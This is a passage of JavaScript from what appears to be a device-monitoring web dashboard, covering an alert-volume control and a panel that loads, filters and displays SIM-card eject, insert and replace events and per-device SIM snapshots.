        const savedVol = localStorage.getItem('stealth_alert_volume_pct');
        if (savedVol !== null) {
            const parsed = Math.min(Math.max(parseInt(savedVol, 10) || 80, 0), 100);
            volSlider.value = String(parsed);
            volLabel.textContent = `${parsed}%`;
        }
        volSlider.addEventListener('input', () => {
            const v = Math.min(Math.max(parseInt(volSlider.value, 10) || 0, 0), 100);
            volLabel.textContent = `${v}%`;
            localStorage.setItem('stealth_alert_volume_pct', String(v));
        });
    }
    document.getElementById('btn-alert-send')?.addEventListener('click', () => sendAlertBeep(false));
    document.getElementById('btn-alert-set-default')?.addEventListener('click', () => sendAlertBeep(true));
    document.getElementById('alert-sound-upload')?.addEventListener('change', (e) => {
        const file = e.target.files?.[0];
        if (file) uploadAlertSoundFile(file);
        e.target.value = '';
    });
    loadAlertSounds();
    if (ui.remoteClientSelect?.value) {
        loadChatMessages(ui.remoteClientSelect.value);
    }
}

// ════════════════════════════════════════════════════════════════════════════
// SIM CARD EVENTS PANEL (EJECT / INSERT / REPLACE HISTORY)
// ════════════════════════════════════════════════════════════════════════════

const simState = {
    events: [],
    snapshots: {},
    selectedClient: '',
};

function formatSimEventBadge(eventType) {
    const t = String(eventType || 'UNKNOWN').toUpperCase();
    if (t.includes('EJECT')) {
        return { cls: 'sim-pill sim-pill--eject', label: t.replace(/_/g, ' ') };
    }
    if (t.includes('INSERT')) {
        return { cls: 'sim-pill sim-pill--insert', label: t.replace(/_/g, ' ') };
    }
    if (t.includes('REPLAC')) {
        return { cls: 'sim-pill sim-pill--replace', label: t.replace(/_/g, ' ') };
    }
    return { cls: 'sim-pill', label: t.replace(/_/g, ' ') };
}

function formatSimIdCell(ev) {
    if (ev.serial && String(ev.serial).trim()) {
        return `ICCID: ${ev.serial}`;
    }
    if (typeof ev.sub_id === 'number' && ev.sub_id >= 0) {
        return `SubID: ${ev.sub_id}${ev.mcc_mnc ? ` (${ev.mcc_mnc})` : ''}`;
    }
    if (ev.mcc_mnc) return `PLMN: ${ev.mcc_mnc}`;
    return '—';
}

function syncSimDeviceFilterOption(clientId) {
    const sel = document.getElementById('sim-device-filter');
    if (!sel) return;
    const known = new Set();
    Object.keys(simState.snapshots).forEach(k => known.add(k));
    simState.events.forEach(ev => { if (ev.client_id) known.add(ev.client_id); });
    if (ui.remoteClientSelect) {
        Array.from(ui.remoteClientSelect.options).forEach(o => {
            if (o.value) known.add(o.value);
        });
    }
    if (clientId) known.add(clientId);

    const current = sel.value;
    const desired = Array.from(known).sort();
    const existing = Array.from(sel.options).slice(1).map(o => o.value);
    if (existing.join('|') !== desired.join('|')) {
        sel.innerHTML = `<option value="">All Devices</option>` +
            desired.map(id => `<option value="${escapeHtml(id)}">${escapeHtml(id)}</option>`).join('');
        if (desired.includes(current)) sel.value = current;
    }
}

function renderSimSnapshotBar() {
    const bar = document.getElementById('sim-snapshot-bar');
    if (!bar) return;
    const target = simState.selectedClient || ui.remoteClientSelect?.value || '';
    const keys = target && simState.snapshots[target] ? [target] : Object.keys(simState.snapshots);
    if (!keys.length) {
        bar.innerHTML = `<span class="status-badge" style="opacity:0.75;">Waiting for device SIM snapshot...</span>`;
        return;
    }
    const chips = [];
    for (const cid of keys) {
        const snap = simState.snapshots[cid];
        const slots = Array.isArray(snap?.slots) ? snap.slots : [];
        if (!slots.length) {
            chips.push(`<span class="status-badge">${escapeHtml(cid)}: No SIM info</span>`);
            continue;
        }
        slots.forEach(s => {
            const slotNum = (typeof s.slot_index === 'number' && s.slot_index >= 0) ? s.slot_index + 1 : '?';
            const isPresent = String(s.state || '').toUpperCase() === 'PRESENT';
            const label = isPresent
                ? `${s.carrier || 'SIM'} ${s.serial ? `(${s.serial})` : (s.sub_id >= 0 ? `(SubID ${s.sub_id})` : '')}`
                : 'Empty';
            const cls = isPresent ? 'status-badge status-badge--green' : 'status-badge status-badge--red';
            const prefix = keys.length > 1 ? `${escapeHtml(cid)} · ` : '';
            chips.push(`<span class="${cls}">${prefix}SIM ${slotNum}: ${escapeHtml(label.trim())}</span>`);
        });
    }
    bar.innerHTML = chips.join('');
}

function renderSimEventsTable() {
    const tbody = document.getElementById('sim-events-tbody');
    const countEl = document.getElementById('sim-events-count');
    if (!tbody) return;
    const filter = simState.selectedClient;
    const list = filter ? simState.events.filter(e => e.client_id === filter) : simState.events;
    if (countEl) countEl.textContent = `${list.length} event${list.length === 1 ? '' : 's'}`;
    if (!list.length) {
        tbody.innerHTML = `<tr><td colspan="6" class="sim-events-empty">No SIM eject or insert events recorded yet.</td></tr>`;
        return;
    }
    tbody.innerHTML = list.map(ev => {
        const badge = formatSimEventBadge(ev.event_type);
        const slotText = (typeof ev.slot_index === 'number' && ev.slot_index >= 0) ? `SIM ${ev.slot_index + 1}` : '—';
        const timeText = ev.occurred_at_ist || (ev.occurred_at ? liveLogFormatTime(ev.occurred_at) : '—');
        const idText = formatSimIdCell(ev);
        return `<tr>
            <td class="sim-mono">${escapeHtml(timeText)}</td>
            <td>${escapeHtml(ev.client_id || '—')}</td>
            <td><span class="${badge.cls}">${escapeHtml(badge.label)}</span></td>
            <td>${escapeHtml(slotText)}</td>
            <td>${escapeHtml(ev.carrier || '—')}</td>
            <td class="sim-mono">${escapeHtml(idText)}</td>
        </tr>`;
    }).join('');
}

async function loadSimEvents() {
    try {
        const qs = simState.selectedClient ? `?client_id=${encodeURIComponent(simState.selectedClient)}&limit=150` : '?limit=150';
        const res = await fetch(`/api/v1/dashboard/sim-events${qs}`);
        if (!res.ok) return;
        const data = await res.json();
        simState.events = Array.isArray(data.events) ? data.events : [];
        if (Array.isArray(data.snapshots)) {
            data.snapshots.forEach(s => {
                if (s && s.client_id) simState.snapshots[s.client_id] = s;
            });
        }
        syncSimDeviceFilterOption();
        renderSimSnapshotBar();
        renderSimEventsTable();
    } catch (_) { }
}

function handleIncomingSimEvent(ev) {
    if (!ev || !ev.event_id) return;
    if (!simState.events.some(x => x.event_id === ev.event_id)) {
        simState.events.unshift(ev);
        if (simState.events.length > 200) simState.events.pop();
    }
    syncSimDeviceFilterOption(ev.client_id);
    renderSimEventsTable();
    const slotLabel = (typeof ev.slot_index === 'number' && ev.slot_index >= 0) ? `SIM ${ev.slot_index + 1}` : 'SIM';
    const isAlert = String(ev.event_type || '').toUpperCase().includes('EJECT') || String(ev.event_type || '').toUpperCase().includes('REPLAC');
    pushIncidentEvent(`SIM ${ev.event_type} (${slotLabel})`, ev.client_id, isAlert);
    showToast(`📶 ${ev.client_id}: ${slotLabel} ${ev.event_type}${ev.carrier ? ' — ' + ev.carrier : ''}`, isAlert ? 'error' : 'info');
}

function handleIncomingSimSnapshot(snap) {
    if (!snap || !snap.client_id) return;
    simState.snapshots[snap.client_id] = snap;
    syncSimDeviceFilterOption(snap.client_id);
    renderSimSnapshotBar();
}

function initSimEventsPanel() {
    const sel = document.getElementById('sim-device-filter');
    if (sel) {
        sel.addEventListener('change', () => {
            simState.selectedClient = sel.value || '';
            loadSimEvents();
        });
    }
    document.getElementById('btn-refresh-sim-events')?.addEventListener('click', () => {
        loadSimEvents();
    });
    loadSimEvents();
}
